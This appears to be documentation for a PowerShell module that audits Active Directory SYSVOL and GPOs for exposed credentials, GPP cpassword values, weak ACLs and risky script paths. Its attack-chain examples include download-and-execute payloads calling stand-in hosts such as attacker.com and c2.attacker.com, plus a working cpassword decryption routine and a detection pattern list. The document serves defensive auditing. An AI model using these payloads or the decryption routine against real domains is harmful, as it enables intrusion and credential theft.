# SYSVOL Security Audit Module

## Purpose

The `AD-PowerAdmin_SysvolAudit` module implements automated auditing of SYSVOL and NETLOGON
across six threat categories: script inventory baseline, embedded credentials in scripts,
decryptable GPP cpassword values, misconfigured write permissions on SYSVOL content, excessive
GPO delegation, and GPO script references pointing to externally controlled paths.

Each audit produces a timestamped report in the `Reports/` directory. The full audit wrapper
prints a consolidated summary table on completion.

---

## Why SYSVOL Is a High-Value Attack Target

SYSVOL is a domain-wide shared folder replicated to every Domain Controller. It holds Group
Policy Objects, logon and startup scripts, and software deployment resources. Every
authenticated domain user -- including standard employees, contractors, service accounts, and
any machine account -- has read access to the entire SYSVOL tree by design.

This universal readability is the root of the risk. Scripts stored in SYSVOL were written at
a time when the author assumed only administrators could reach them. That assumption is false.
A low-privilege attacker with a single valid domain credential can browse SYSVOL as freely as
any administrator.

The content of SYSVOL directly controls what runs on computers. A startup script runs as
SYSTEM on every machine affected by the GPO at every boot. A logon script runs as the
authenticated user at every login. A software installation package deploys with SYSTEM
privileges. Any misconfiguration that lets an attacker influence that content -- whether by
reading a plaintext credential, overwriting a file, manipulating a delegation, or hijacking
a referenced server -- translates directly into code execution on domain infrastructure.

---

## Audit Catalog

| Function | What It Finds |
|----------|--------------|
| `Get-SysvolScriptInventory` | All script and config files in SYSVOL and NETLOGON |
| `Search-SysvolScriptRisks` | Embedded credentials and dangerous execution patterns in scripts |
| `Search-SysvolGppCpassword` | GPP XML files containing cpassword values |
| `Search-SysvolPermissions` | SYSVOL ACLs granting write access to broad principals |
| `Search-GpoDelegation` | GPOs with edit rights assigned to non-Tier-0 identities |
| `Search-GpoExternalScriptPaths` | GPO script references pointing outside SYSVOL/NETLOGON; ACL check on those paths |
| `Start-SysvolAudit` | Run all six audits in sequence; print summary |
| `Start-SysvolGppCpasswordCheck` | Lightweight daily scheduled cpassword check (toggle-controlled) |

Two private helpers (`Get-SysvolRoots`, `Get-SysvolScriptFiles`) are used internally and not
exported.

---

## Audit 1 -- Script Inventory

### What It Does

`Get-SysvolScriptInventory` walks both the SYSVOL and NETLOGON shares and records every file
with an extension commonly used for scripts or configuration: `.ps1`, `.bat`, `.cmd`, `.vbs`,
`.js`, `.wsf`, `.hta`, `.xml`, `.ini`, `.config`, `.txt`. Output includes full path, filename,
extension, size, last-write timestamp, and which share (SYSVOL or NETLOGON) the file came from.

### Why It Matters

The inventory establishes a baseline. Most organisations have no documented record of what
scripts exist in SYSVOL. Orphaned scripts -- those no longer referenced by any active GPO --
are attack surface without administrative value. A script that ran during a migration in 2019
may contain credentials for an account that was never decommissioned. A configuration file left
by a previous tool may point to a server that no longer exists. An unexpected script with a
recent `LastWriteTime` on a production domain may indicate that an attacker has already written
something.

### How to Use the Inventory

- Sort by `LastWriteTime` descending. Any recently modified script that you cannot account for
  should be treated as a potential indicator of compromise.
- Filter for extensions `.ps1`, `.bat`, `.cmd`. These are the highest-value execution targets.
- Cross-reference against active GPO script assignments. Files not referenced by any current GPO
  have no operational purpose and should be removed.
- Look for files in unexpected locations. SYSVOL scripts should live under
  `Policies\{GUID}\Machine\Scripts\` or `Policies\{GUID}\User\Scripts\`. Files at the root of
  the SYSVOL or NETLOGON share, or in custom subdirectories, are anomalous.

---

## Audit 2 -- Credential and Risk Pattern Scan

### What It Does

`Search-SysvolScriptRisks` reads every script and configuration file found by the inventory
and applies two sets of patterns:

**Critical patterns (regex):** `cpassword\s*=\s*"`, `password\s*=`, `passwd\s*=`, `pwd\s*=`,
`/user:`, `-Password\s`, `New-Object PSCredential`, `-P\s`

**High patterns (literal string):** `credential`, `creds`, `secret`, `token`, `apikey`,
`api_key`, `client_secret`, `net use`, `runas`, `sqlcmd`, `IEX`, `Invoke-Expression`,
`DownloadString`, `WebClient`, `Invoke-WebRequest`, `ExecutionPolicy Bypass`, `-EncodedCommand`

Every match is exported with the file path, line number, full line content, the matched pattern,
and the risk level. No automatic filtering is applied.

### The Threat: Plaintext Credentials Readable by All Domain Users

Scripts in SYSVOL and NETLOGON are read by the SYSTEM account on every machine and by the user
context during logon. Administrators write scripts against the assumption that only they can
reach these files. That assumption has never been true -- all authenticated domain users can
read SYSVOL.

A credential found in a SYSVOL script is not a credential protected by file permissions. It is
a credential exposed to every person and every process in the domain that has authenticated.

**Typical credential patterns in SYSVOL scripts:**

```powershell
# Service account used to mount a share
net use Z: \\fileserver\data /user:CORP\svc_backup BackupP@ss1!

# SQL connection string in a logon script
sqlcmd -S sqlserver\instance -U sa -P "DatabaseAdmin2020" -Q "EXEC sp_who"

# PSCredential constructed inline
$cred = New-Object PSCredential("CORP\admin", (ConvertTo-SecureString "Admin@123" -AsPlainText -Force))

# RunAs pattern with embedded credential
runas /user:CORP\localadmin "cmd.exe"
```

### The Attack Chain

1. Attacker authenticates to the domain with any valid credential (phishing, credential
   stuffing, brute force of a weak account).
2. Attacker mounts `\\domain\SYSVOL` and recursively searches for patterns associated with
   credential storage. PowerShell one-liner: `Select-String -Path \\domain\SYSVOL\* -Pattern
   'password\s*=' -Recurse`.
3. Attacker finds a plaintext credential for a service account, local administrator account,
   or database account.
4. Attacker authenticates using that credential, performs lateral movement, escalates privileges.

In many observed compromises, the credential in a SYSVOL script belongs to a domain
administrator or a service account with elevated rights. The script was written years ago and
the password has never been changed because "the script needs it."

### The Threat: Dangerous Execution Patterns

High-severity patterns like `IEX`, `DownloadString`, `WebClient`, `-EncodedCommand`, and
`ExecutionPolicy Bypass` indicate scripts that download and execute code at runtime. These
patterns in SYSVOL scripts mean that the startup or logon process reaches out to external
infrastructure. An attacker who can manipulate the external resource (via DNS, writable share,
compromised server) can inject code that runs on every affected machine.

`ExecutionPolicy Bypass` and `-EncodedCommand` in a logon or startup script are common
indicators of scripts that were written to circumvent security controls. They warrant review
regardless of whether a credential is present.

### Triage Workflow

The scan intentionally does not filter results. Pattern matches on `password` include comment
lines, documentation strings, variable names, and example values alongside real credentials.
For every Critical finding:

1. Read the `LineContent` field. Is the value a real string literal or a variable reference?
   `$password = "P@ssword!"` is a credential. `# Password must be changed` is a comment.
2. If the value is a real credential, identify the account. Look up the account in Active
   Directory: is it enabled? What groups is it in? When was the password last set?
3. Determine which GPO references this script. Use `Get-GPO -All | Get-GPPermission` or the
   External Script Paths audit to correlate.
4. Check who has write access to the script file using the Permission Scan output.
5. Rotate the credential immediately. Remove it from the script and replace with a managed
   secrets solution (gMSA, Windows Credential Manager, or a secrets vault).

---

## Audit 3 -- GPP cpassword

### What It Does

`Search-SysvolGppCpassword` targets the six Group Policy Preference XML file types that store
account configuration: `Groups.xml`, `Services.xml`, `ScheduledTasks.xml`, `DataSources.xml`,
`Drives.xml`, `Printers.xml`. Each file is searched for the `cpassword` attribute. Findings are
classified as Critical (non-empty value present) or Info (attribute exists but is empty).

### Background: What GPP Passwords Are

Group Policy Preferences, introduced in Windows Server 2008, allowed administrators to
configure user accounts, local groups, scheduled tasks, mapped drives, and services through
Group Policy. To support scenarios like setting a local administrator password or configuring a
service account, GPP stored encrypted passwords in XML files inside SYSVOL.

Microsoft used AES-256 encryption for the cpassword values and published the static encryption
key in their MSDN documentation. The key is:

```
4e 99 06 e8  fc b6 6c c9  fa f4 93 10  62 0f fe e8
f4 96 e8 06  cc 05 79 90  20 9b 09 a4  33 b6 6c 1b
```

Because the key is public and the algorithm is deterministic, any cpassword value found in
SYSVOL is immediately decryptable by anyone with read access to SYSVOL -- which means every
authenticated domain user. Microsoft addressed this in MS14-025 (May 2014) by removing the
ability to set new cpassword values through the GUI. However, existing cpassword values in SYSVOL
were not automatically removed. Environments that have existed since before 2014, or that
restored from old backups, may still have active cpassword values.

### Decrypting a cpassword Value

Any domain user can decrypt a cpassword in seconds using built-in PowerShell:

```powershell
$Encrypted = "YCpkBwj/GlMzEHG+l5TVSA3+PKJaGONAeJPBKRLHXFU="
$Key = [byte[]]@(0x4e,0x99,0x06,0xe8,0xfc,0xb6,0x6c,0xc9,0xfa,0xf4,0x93,0x10,
                 0x62,0x0f,0xfe,0xe8,0xf4,0x96,0xe8,0x06,0xcc,0x05,0x79,0x90,
                 0x20,0x9b,0x09,0xa4,0x33,0xb6,0x6c,0x1b)
$Padding  = 4 - ($Encrypted.Length % 4)
if ($Padding -ne 4) { $Encrypted += '=' * $Padding }
$Bytes    = [System.Convert]::FromBase64String($Encrypted)
$AES      = [System.Security.Cryptography.AesCryptoServiceProvider]::new()
$AES.Mode = [System.Security.Cryptography.CipherMode]::CBC
$AES.Key  = $Key
$AES.IV   = $Bytes[0..15]
[System.Text.Encoding]::Unicode.GetString($AES.CreateDecryptor().TransformFinalBlock($Bytes, 16, $Bytes.Length - 16))
```

### The Attack Chain

1. Attacker authenticates with any domain credential.
2. Attacker recursively searches SYSVOL for the known GPP file types:
   `Get-ChildItem \\domain\SYSVOL -Recurse -Include Groups.xml,Services.xml,ScheduledTasks.xml`
3. Attacker finds a `Groups.xml` file with a cpassword attribute. This file was created during
   a domain migration in 2016 to set a standard local administrator password across all machines.
4. Attacker decrypts the cpassword value in seconds using the published key.
5. The decrypted credential is the local administrator password on potentially hundreds of
   machines. Attacker uses it to authenticate to any domain-joined host, dump LSASS, and extract
   additional credentials including Domain Admin hashes.

### Why Zero False Positives

The `cpassword` attribute is specific to Microsoft's GPP encryption scheme. It does not appear
in configuration files for any other purpose. If `Search-SysvolGppCpassword` reports a match,
a cpassword value exists in SYSVOL. There is no ambiguity to triage.

### Remediation

1. For every file reported by the scan, open the file and locate the cpassword attribute.
2. Identify what the credential was used for (local admin password, service account, drive map).
3. Rotate the credential immediately. Treat it as fully compromised from the moment it was
   stored as a cpassword value.
4. Remove the GPP setting that created the cpassword. Delete the XML file or remove the
   cpassword attribute from it.
5. For local administrator management, replace GPP with Microsoft Local Administrator Password
   Solution (LAPS), which generates unique per-machine passwords stored in AD and never exposed
   through SYSVOL.
6. Enable MS14-025 protections if not already applied. This prevents new cpassword values from
   being created through the GPMC interface.

---

## Audit 4 -- SYSVOL Permission Scan

### What It Does

`Search-SysvolPermissions` enumerates every file and folder in the SYSVOL share and reads the
ACL on each object. ACEs granting write, modify, or FullControl to any of the following
principals are flagged: `Everyone`, `Authenticated Users`, `Domain Users`, `Domain Computers`,
`BUILTIN\Users`.

Risk classification:
- **Critical**: A script file (`.ps1 .bat .cmd .vbs .js .wsf .hta`) writable by Everyone,
  Authenticated Users, or Domain Users.
- **High**: A script file writable by Domain Computers or BUILTIN\Users; any SYSVOL folder
  writable by any risky principal.
- **Medium**: A non-executable file (`.xml .ini .config .txt`) writable by a risky principal.

### The Threat: Writable Script Files in SYSVOL

A startup script runs as SYSTEM on every machine affected by the GPO when the machine boots.
A logon script runs in the authenticated user's context at every login. In both cases, the
script runs automatically, without user interaction, on every affected machine, on every
applicable event.

If the script file is writable by Authenticated Users, any domain user can replace it with
arbitrary code. The replacement takes effect at the next boot or logon. The attacker never
needs to touch the GPO, never needs GPO edit rights, and never needs to be a domain
administrator. Write access to the file is the complete attack primitive.

### Attack Chain: Writable Logon Script

Consider a logon script `\\corp.local\NETLOGON\logon.ps1` with an ACL that grants Modify
rights to `Authenticated Users` -- a misconfiguration often introduced when an administrator
copies a script from a workstation with permissive ACLs inherited from a parent folder.

1. Attacker authenticates with any domain credential.
2. Attacker reads the existing `logon.ps1` to understand its structure and avoid breaking it.
3. Attacker appends a payload to the end of the script:
   ```powershell
   $c = New-Object System.Net.WebClient
   $c.DownloadFile('http://attacker.com/payload.exe', "$env:TEMP\payload.exe")
   Start-Process "$env:TEMP\payload.exe"
   ```
4. At the next logon event for any user in the GPO scope, the payload executes in that user's
   context. If any privileged user logs in, their session is immediately compromised.
5. If the same misconfiguration applies to a startup script, the payload executes as SYSTEM on
   every machine reboot, achieving persistent SYSTEM-level access across the entire GPO scope
   without any privileged credential.

### Attack Chain: Writable SYSVOL Folder

Write access to a parent folder is often more dangerous than write access to an individual
file. An attacker with `CreateFiles` rights on a SYSVOL folder can add new files alongside
legitimate ones. If a startup script calls other scripts by relative path or loads modules from
its directory, the attacker can introduce a malicious file that gets loaded at the next
execution.

### Why "Authenticated Users" Should Never Have Write Access to SYSVOL

`Authenticated Users` covers every account that has successfully authenticated to the domain:
standard users, service accounts, contractor accounts, computer accounts, and any account
created by an attacker who has compromised a single low-privilege credential. The set of
identities excluded from `Authenticated Users` is: unauthenticated (guest/anonymous) access and
accounts from untrusted external domains. All other accounts are included by default.

Granting `Authenticated Users` write access to a SYSVOL script is functionally equivalent to
granting write access to anyone who has ever obtained a domain credential through any means.

### Remediation

1. For each Critical or High finding, open the file or folder in Windows Explorer (or use
   `Get-Acl | Set-Acl` in PowerShell) and open its security properties.
2. Remove the excessive ACE. Do not modify the ACE of the offending principal -- remove it
   entirely.
3. Replace it with an explicit Allow ACE for the appropriate administrative group (Domain Admins
   or a specific GPO management group) with only the necessary rights.
4. Verify that the corrected ACE is not inherited from a parent folder. If it is, break
   inheritance on the specific object and apply the corrected explicit ACE.
5. Confirm that the SYSVOL replication mechanism (DFSR) is not reintroducing the permissive ACL.
   Check the DFSR replication topology for any non-standard ACL propagation settings.

The correct ACL for SYSVOL script files: `SYSTEM: FullControl`, `Domain Admins: FullControl`,
`Administrators: FullControl`, `Authenticated Users: ReadAndExecute` (read-only). No write
access for any broad group at any level.

---

## Audit 5 -- GPO Delegation Audit

### What It Does

`Search-GpoDelegation` enumerates every GPO in the domain and checks for `GpoEdit`,
`GpoEditDeleteModifySecurity`, or `GpoCustom` permissions assigned to principals outside the
expected Tier-0 set. The following trustees are excluded as legitimate GPO administrators:
`Domain Admins`, `Enterprise Admins`, `SYSTEM`, `NT AUTHORITY\SYSTEM`, `CREATOR OWNER`,
`Group Policy Creator Owners`, `Administrator`.

Each finding includes:
- **GPOName / GPOGuid**: The specific GPO and its identifier for lookup in GPMC.
- **Trustee / TrusteeType / TrusteeSid**: The identity that holds the excessive permission.
- **Permission / CustomRights**: The GPO permission type. For `GpoCustom`, the raw
  ActiveDirectory rights from the GPO's AD security descriptor are resolved and displayed.
- **LinkedToTier0**: Whether this GPO is linked to the Domain Controllers OU or domain root.
  Findings on Tier-0-linked GPOs are classified Critical.
- **VulnerabilityDetail / Impact / Remediation**: Narrative explanation of the specific
  misconfiguration, what an attacker can do with it, and step-by-step remediation in GPMC.

### What GPO Edit Rights Actually Allow

GPO edit rights in GPMC present as a clean delegation interface: an administrator grants a
helpdesk group the ability to edit a specific GPO. Behind that interface is the ability to
change any setting in the GPO, including:

- **Startup and shutdown scripts**: Add or replace scripts that execute as SYSTEM on every
  computer in the GPO's scope at every boot. No file write permission required -- the script
  command lives in the GPO itself.
- **Logon and logoff scripts**: Add or replace scripts that execute in every user's context
  at every logon.
- **Software Installation**: Add a software deployment package pointing to an attacker-controlled
  share. The package installs with SYSTEM privileges on every affected computer.
- **Registry policy**: Write arbitrary registry values. Used to persist malicious configuration,
  disable endpoint controls, or stage payloads.
- **Security policy**: Modify password policies, account lockout settings, audit policies, or
  user rights assignments. Remove the requirement for password complexity. Grant "Log on as a
  service" to an attacker-controlled account. Disable Windows Firewall.
- **Administrative templates**: Configure hundreds of security-relevant settings across browsers,
  Windows components, and third-party software.

An attacker with GPO edit rights does not need write access to any file in SYSVOL. The attack
surface is the GPO itself, accessed through the standard GPMC interface or the GroupPolicy
PowerShell module.

### The Threat Escalation Path

Excessive GPO delegation is frequently introduced through legitimate operational needs that are
never cleaned up. A service desk group receives edit rights on a specific GPO during a project.
The project ends. The delegation remains. Years later, an attacker who compromises any service
desk account inherits those rights.

**Attack chain for a GPO linked to a workstation OU:**

1. Attacker compromises a service desk account via phishing.
2. The account holds `GpoEdit` on the "Default Workstation Policy" GPO, which applies to all
   domain-joined workstations.
3. Attacker opens GPMC (or runs `Set-GPRegistryValue`), navigates to the GPO, and adds a
   startup script pointing to `\\attacker-controlled-server\share\payload.ps1`.
4. At the next Group Policy refresh (default: 90 minutes, or immediately at next boot), every
   workstation in scope downloads and executes the payload as SYSTEM.
5. Attacker now has SYSTEM access on every workstation. Dumps LSASS on a workstation where a
   privileged user recently logged in. Obtains Domain Admin credentials.

**Attack chain for a GPO linked to the Domain Controllers OU (Critical finding):**

This is a single-step path to full domain compromise. An attacker with GPO edit rights on any
GPO linked to the Domain Controllers OU can add a startup script that runs as SYSTEM on every
Domain Controller at every boot. SYSTEM on a Domain Controller is indistinguishable from
Domain Admin in practice. The attacker can dump the NTDS.dit, extract all password hashes, and
achieve persistent Domain Admin access.

### Understanding GpoCustom Permissions

When `Search-GpoDelegation` reports a `GpoCustom` permission, it means the trustee's Active
Directory ACE on the GPO object does not map cleanly to one of the standard GPMC permission
levels (`GpoRead`, `GpoApply`, `GpoEdit`, `GpoEditDeleteModifySecurity`). This occurs when:

- A tool or script modified the GPO ACL directly at the AD level rather than through GPMC.
- A permission was granted for a specific attribute or extended right rather than at the object
  level.
- An administrator used `Set-Acl` or `dsacls` to grant rights that GPMC cannot represent in its
  standard interface.

The `CustomRights` field in the report output shows the raw `ActiveDirectoryRights` flags and
any resolved extended-right GUIDs (e.g., "ReadProperty, WriteProperty on [Apply Group Policy]").
This level of detail is necessary to determine whether a GpoCustom ACE is benign (read-only
with Apply Group Policy, used for WMI filtering) or dangerous (WriteProperty on all attributes,
equivalent to full edit access achieved through the back channel).

### Remediation

1. Open GPMC (`gpmc.msc`) on a Domain Controller or management workstation.
2. Navigate to **Group Policy Objects** in the left pane.
3. Select the GPO named in the finding.
4. Click the **Delegation** tab.
5. Locate the trustee listed in the `Trustee` field.
6. If the delegation has no current business justification: click **Remove**.
7. If the delegation is legitimately needed: click **Advanced** and reduce the effective
   permission to Read only. Verify the resulting permission level shows as `GpoRead` -- not
   `GpoEdit` or `GpoCustom`.
8. For `GpoCustom` findings where the raw rights indicate write-level access: remove the ACE
   entirely and re-add the trustee through the GPMC Delegation tab with the minimum required
   standard permission.
9. Document any approved delegations in a change record with the business justification and
   a review date.

---

## Audit 6 -- External GPO Script Paths

### What It Does

`Search-GpoExternalScriptPaths` exports every GPO definition as XML using `Get-GPOReport` and
searches the exported XML for UNC path references that do not resolve into SYSVOL or NETLOGON.
For each discovered external path, it then attempts to read the ACL and flags any ACE granting
write-level access to broad principals using the same criteria as the Permission Scan.

**Path classification:**
- **High**: The UNC server component does not match the domain FQDN -- the path references
  infrastructure outside the domain.
- **Medium**: The UNC server matches the domain FQDN but the path is not under SYSVOL or
  NETLOGON (e.g., a DFS namespace on a domain member server).

**Drive-map exclusion:** UNC paths appearing in GPO drive-mapping XML attributes (`path="\\..."`)
are filtered out. Mounting a shared folder is not a script execution risk.

**Permission findings** are consolidated by path in the terminal report: each path appears
once, with all matching ACEs summarized in a single `IdentitiesAndRights` line. The CSV export
retains individual ACE rows for forensic completeness.

Each permission finding carries four traceability fields: `SourceGPOName`, `SourceGPOGuid`,
`GPOSetting`, and `Note` -- so an administrator can immediately identify which GPO references
the flagged path and in what capacity.

### The Threat: Writable External Script Share

When a GPO startup or logon script points to an external UNC path, the file served from that
path executes on every machine or user in the GPO's scope. If the ACL on that UNC path permits
broad write access, any principal in that ACL can replace the script with a malicious version.

This bypasses all GPO delegation controls. An attacker does not need any GPO rights. They need
only the file system write permission on the external share.

**Attack chain: Startup script on a writable file server share**

Consider a GPO "Domain Workstation Policy" with a startup script:
```
\\fileserver.corp.local\IT\scripts\startup.ps1
```

The share `IT\scripts` was created by the IT team and the "Domain Users" group has Modify
rights because administrators use it as a general-purpose distribution point.

1. Attacker authenticates with any domain credential.
2. Attacker mounts `\\fileserver.corp.local\IT\scripts\` and replaces `startup.ps1` with a
   version that includes the original content plus a malicious payload:
   ```powershell
   # [original script content preserved to avoid detection]
   # [malicious payload appended:]
   $lp = "$env:ProgramData\update.exe"
   (New-Object Net.WebClient).DownloadFile('http://c2.attacker.com/agent.exe', $lp)
   Start-Process $lp
   ```
3. At the next boot of any computer in the "Domain Workstation Policy" scope, Windows downloads
   and applies Group Policy, executes `startup.ps1`, and the payload runs as SYSTEM.
4. Attacker has persistent SYSTEM-level code execution on every workstation in the domain
   without holding any domain administrative rights.

### The Threat: Domain Users Write Access on an Executable File

The report uses distinct risk levels based on which principal holds write access:

- `Authenticated Users` or `Domain Users` write on an executable: **Critical** -- any domain
  account (including accounts an attacker creates or compromises) can overwrite the file.
- `Domain Computers` write on an executable: **High** -- any domain-joined machine's computer
  account can overwrite the file. Achievable via code execution on any domain host.
- `BUILTIN\Users` write on an executable: **High** -- all users who have authenticated to the
  hosting server can overwrite the file.

In all cases, the write access gives an attacker the ability to influence what code runs on
every computer in the GPO's scope. The difference is the effort required to exploit it.

### The Threat: Writable Parent Directory

Write access to the directory containing a GPO-referenced script is often more dangerous than
write access to the file itself. An attacker with `CreateFiles` rights on the directory can:

- Add a new file alongside the legitimate script. If the script loads modules or dot-sources
  other files from the same directory, a new file with a predictable name may be loaded
  automatically.
- Delete the legitimate script and replace it with a malicious one. Directory write access
  typically implies delete and create rights.
- Add a file whose name matches a future software deployment package, preemptively placing a
  trojanized version before the legitimate one is deployed.

The report flags directories with write access separately and classifies them as High risk
regardless of what files currently exist inside them.

### The Threat: Installer Files on Software Distribution Points

MSI and EXE files referenced by GPO software deployment settings or startup scripts are
especially high-value targets. A domain workstation that boots and runs
`\\distro\software\agent-2.1.msi` installs whatever MSI file is at that path at that moment.
If the MSI is replaced with a trojanized version before the machine boots, the trojanized
installer runs with SYSTEM privileges.

The `Critical` classification on an installer file means the window between a valid backup or
installation event and the next affected machine boot is the entire attack window. Remediation
should happen before the next machine startup cycle.

### The Threat: DNS Tombstoning (Unreachable Paths)

When an external path cannot be reached from the scanning host, the permission check records
the path with `RiskLevel = Info` and `Note = 'Path not reachable from this host'`. This is not
a clean result -- it is a deferred risk.

**DNS tombstoning attack chain:**

1. Three years ago, a GPO startup script was configured to call
   `\\deploy-server.corp.local\scripts\patch.bat`. The server "deploy-server" was
   decommissioned in 2023. The DNS record was deleted. The GPO was never updated.
2. The DNS name `deploy-server` is now unclaimed.
3. An attacker who knows this configuration (by reading the GPO definition from SYSVOL) can
   register a new domain-joined computer named `deploy-server`, or create a DNS A record
   pointing to a machine they control.
4. The next time any computer in the GPO's scope boots and applies Group Policy, it resolves
   `\\deploy-server.corp.local\scripts\patch.bat` to the attacker's machine and executes
   whatever file the attacker serves.
5. This attack requires no write access to SYSVOL, no GPO rights, and no modification to any
   existing resource. The entire attack surface is a DNS name that was never cleaned up.

Every `Info`-level finding in the external path permissions report represents a potential DNS
tombstoning target. The appropriate remediation is to determine whether the referenced server
is permanently decommissioned and, if so, update the GPO to remove the reference.

### Remediation by Finding Type

**Writable script file on external share:**
1. Identify the share using the `SourceGPOName` and `SourceGPOGuid` fields to locate the
   specific GPO in GPMC.
2. Confirm the external path is intentional. If the script should live in SYSVOL, move it there
   and update the GPO reference.
3. If the external path is legitimate (e.g., a DFS namespace for large binary deployment):
   remove write access from all broad principals. Grant write access only to the specific
   administrative accounts or groups responsible for maintaining that content.
4. Verify by re-running `Search-GpoExternalScriptPaths` after the ACL change.

**Writable installer file on software distribution point:**
1. Remove write access from all non-administrative principals immediately.
2. Verify the current installer file has not been tampered with. Compare its hash against the
   known-good vendor hash or a backup copy.
3. Consider signing installer files and enforcing signature validation if the deployment
   mechanism supports it.

**Unreachable path (decommissioned server):**
1. Confirm the server is permanently decommissioned by checking DNS, DHCP, and Active Directory
   computer objects.
2. Check whether the DNS name could be re-registered. If it can, the tombstoning risk is active.
3. Open the GPO identified in `SourceGPOName` in GPMC. Navigate to the script or software
   installation setting that references the path. Remove or update the reference.
4. If no current script references this path and the path appears only in legacy GPO XML,
   check whether the GPO itself should be disabled or deleted.

---

## Module Integration

**Module file names:**
- `Modules/AD-PowerAdmin_SysvolAudit.psm1`
- `Modules/AD-PowerAdmin_SysvolAudit.psd1`

**Module version:** 1.0 | **Channel:** Production

**Main menu entry:**
`SYSVOL Security Audit` -> opens `Enter-SubMenu 'SysvolAuditMenu'`

**Submenu key:** `SysvolAuditMenu`

**Submenu items:**

| Key | Title | Command |
|-----|-------|---------|
| `SysvolInventory` | Script Inventory | `Get-SysvolScriptInventory` |
| `SysvolSecrets` | Credential & Risk Pattern Scan | `Search-SysvolScriptRisks` |
| `SysvolGppCpassword` | GPP cpassword Scan | `Search-SysvolGppCpassword` |
| `SysvolPermissions` | Permission Scan | `Search-SysvolPermissions` |
| `GpoDelegation` | GPO Delegation Audit | `Search-GpoDelegation` |
| `GpoExternalPaths` | External Script Paths | `Search-GpoExternalScriptPaths` |
| `SysvolFullAudit` | Full SYSVOL Audit | `Start-SysvolAudit` |

**Unattended job keys:**

| Key | Daily | Command | Trigger |
|-----|-------|---------|---------|
| `SysvolGppCpasswordCheck` | Yes | `Start-SysvolGppCpasswordCheck` | Runs daily if `$global:SysvolGppCpasswordAudit = $true` |
| `SysvolFullAudit` | No | `Start-SysvolAudit` | On-demand via `-JobName SysvolFullAudit` |

**Unattended invocation examples:**
```powershell
.\AD-PowerAdmin.ps1 -Unattended -JobName SysvolGppCpasswordCheck
.\AD-PowerAdmin.ps1 -Unattended -JobName SysvolFullAudit
```

---

## Settings

One setting is added to `AD-PowerAdmin_settings.ps1`:

| Variable | Type | Default | Purpose |
|----------|------|---------|---------|
| `$global:SysvolGppCpasswordAudit` | bool | `$false` | Enables daily GPP cpassword check |

Set to `$true` to enable the `SysvolGppCpasswordCheck` daily job. When `$false`,
`Start-SysvolGppCpasswordCheck` returns silently with no action.

All manual audit functions (the submenu items) are always available regardless of this setting.

---

## Output

### Formatted Console Report

Every scan function renders a formatted, color-coded report directly in the terminal immediately
after completing its scan. The console report uses `Show-AuditReport` from `AD-PowerAdmin_Utils`
and is structured as follows:

- A header line showing the report title, total finding count, and per-severity breakdown.
- Each finding displayed as a card, ordered by severity (Critical first).
- A severity badge (`[CRITICAL]`, `[HIGH]`, `[MEDIUM]`, `[INFO]`) colored in the terminal.
- Compact key/value pairs for identifying fields (path, identity, rights, etc.).
- Wrapped multi-line paragraphs for explanation fields (`VulnerabilityDetail`, `Impact`,
  `Remediation`, `SecurityImpact`, `ExploitScenario`, `AccessRequired`, `LeastPrivDev`).
- Empty fields are silently skipped; the `CustomRights` field appears only on `GpoCustom`
  delegation findings.

When `Start-SysvolAudit` runs all six scans in sequence, each function prints its own formatted
report progressively as it completes, followed by the aggregate summary table. All sections are
also written to a single consolidated plain-text file
(`SysvolAudit-FullReport_<timestamp>.txt`) for offline review.

`Show-AuditReport` is a shared utility available to all AD-PowerAdmin modules.

### CSV Export

All reports are also written to `$global:ReportsPath` (the `Reports/` directory) as timestamped
CSV files via `Export-AdPowerAdminData`.

| Report Name | Function | Key Fields |
|-------------|----------|------------|
| `SysvolAudit-Inventory_<timestamp>.csv` | `Get-SysvolScriptInventory` | FullName, FileName, Extension, SizeBytes, LastWriteTime, Location |
| `SysvolAudit-ScriptRisks_<timestamp>.csv` | `Search-SysvolScriptRisks` | FilePath, LineNumber, LineContent, MatchedPattern, RiskLevel, Location |
| `SysvolAudit-GppCpassword_<timestamp>.csv` | `Search-SysvolGppCpassword` | FilePath, GppFileType, LineNumber, LineContent, RiskLevel |
| `SysvolAudit-Permissions_<timestamp>.csv` | `Search-SysvolPermissions` | ObjectPath, ObjectType, Identity, FileSystemRights, AccessControlType, RiskLevel |
| `SysvolAudit-GpoDelegation_<timestamp>.csv` | `Search-GpoDelegation` | GPOName, GPOGuid, GPOStatus, Trustee, TrusteeType, TrusteeSid, Permission, CustomRights, LinkedToTier0, RiskLevel, VulnerabilityDetail, Impact, Remediation |
| `SysvolAudit-ExternalPaths_<timestamp>.csv` | `Search-GpoExternalScriptPaths` | GPOName, GPOGuid, ScriptType, IsExternal, ReferencedShare, RiskLevel, LineContent |
| `SysvolAudit-ExternalPathPermissions_<timestamp>.csv` | `Search-GpoExternalScriptPaths` | ExternalPath, ObjectType, Identity, FileSystemRights, AccessControlType, RiskLevel, SourceGPOName, SourceGPOGuid, GPOSetting, SecurityImpact, ExploitScenario, AccessRequired, LeastPrivDev, Note |

The `Location` field in inventory and credential scan output is `SYSVOL` or `NETLOGON`.

The `RiskLevel` field uses four values: `Critical`, `High`, `Medium`, `Info`.
`Info` is used in the external path permissions report when a path was discovered but could not
be reached from the scanning host -- investigate all `Info` entries for the DNS tombstoning risk.

---

## GroupPolicy Module Dependency

`Search-GpoDelegation` and `Search-GpoExternalScriptPaths` require the `GroupPolicy`
PowerShell module, which is part of RSAT (Remote Server Administration Tools).

If the module is not available, both functions print a warning and return without results.
No error is thrown and no other audit functions are affected.

**To install RSAT-GPMC on Windows Server:**
```powershell
Install-WindowsFeature GPMC
```

**To install on Windows 10/11 (as a Capability):**
```powershell
Add-WindowsCapability -Online -Name Rsat.GroupPolicy.Management.Tools~~~~0.0.1.0
```

Alternatively, run AD-PowerAdmin directly from a Domain Controller where the GroupPolicy
module is available by default.

---

## Severity Classification

### Critical

Conditions requiring immediate remediation before the next startup or logon cycle:
- `cpassword` found in any SYSVOL GPP XML file with a non-empty value.
- Credential patterns matching password assignment, PSCredential construction, or `/user:` flags.
- Script files (`.ps1 .bat .cmd .vbs .js .wsf .hta`) with write/modify/FullControl granted to
  Everyone, Authenticated Users, or Domain Users.
- GPO linked to the Domain Controllers OU or domain root with edit rights held by a
  non-Tier-0 identity.
- Executable or installer file on an external path writable by Everyone, Authenticated Users,
  or Domain Users.

### High

Conditions requiring prompt review within the current maintenance window:
- Dangerous execution patterns in scripts: `IEX`, `DownloadString`, `WebClient`,
  `Invoke-WebRequest`, `ExecutionPolicy Bypass`, `-EncodedCommand`.
- Script credential indicators: `credential`, `creds`, `secret`, `token`, `apikey`,
  `client_secret`, `net use`, `runas`, `sqlcmd`.
- Write/modify access on SYSVOL script files by Domain Computers or BUILTIN\Users.
